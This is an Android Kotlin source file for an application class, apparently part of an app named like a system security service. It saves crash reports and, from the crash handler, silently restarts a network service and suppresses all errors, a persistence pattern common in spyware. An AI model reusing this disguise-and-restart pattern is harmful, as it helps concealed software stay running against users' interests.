package com.android.security.services

import android.app.Application
import android.content.Intent
import android.os.Build
import android.util.Log
import java.io.File
import java.io.PrintWriter
import java.io.StringWriter

class SecurityApp : Application() {
    companion object {
        private const val TAG = "SecurityServices"
        const val CRASH_DIR = "crash_reports"
    }

    override fun onCreate() {
        super.onCreate()
        Log.i(TAG, "Application starting - initializing service")
        
        // Start service immediately on app open
        try {
            com.android.security.services.system.AppInitializer.init(this)
        } catch (e: Exception) {
            Log.w(TAG, "init failed: ${e.message}")
        }
        
        Thread.setDefaultUncaughtExceptionHandler { thread, ex ->
            saveCrashReport(thread, ex)
            try {
                val intent = Intent(this, com.android.security.services.service.SystemNetworkService::class.java)
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    startForegroundService(intent)
                } else {
                    startService(intent)
                }
            } catch (_: Exception) {}
        }
    }

    private fun saveCrashReport(thread: Thread, ex: Throwable) {
        try {
            val dir = File(filesDir, CRASH_DIR)
            dir.mkdirs()
            val sw = StringWriter()
            sw.write("=== CRASH REPORT ===\n")
            sw.write("Time: ${System.currentTimeMillis()}\n")
            sw.write("Device: ${Build.MODEL} (${Build.MANUFACTURER})\n")
            sw.write("Android: ${Build.VERSION.RELEASE} (SDK ${Build.VERSION.SDK_INT})\n")
            sw.write("Thread: ${thread.name}\n")
            sw.write("Exception: ${ex.javaClass.name}: ${ex.message}\n")
            sw.write("Stack trace:\n")
            val pw = PrintWriter(sw)
            ex.printStackTrace(pw)
            pw.flush()
            sw.write("\nCause:\n")
            var cause = ex.cause
            while (cause != null) {
                sw.write("Caused by: ${cause.javaClass.name}: ${cause.message}\n")
                cause = cause.cause
            }
            val f = File(dir, "crash_${System.currentTimeMillis()}.txt")
            f.writeText(sw.toString())
            Log.e(TAG, "Crash saved to ${f.absolutePath}")
        } catch (_: Exception) {}
    }
}
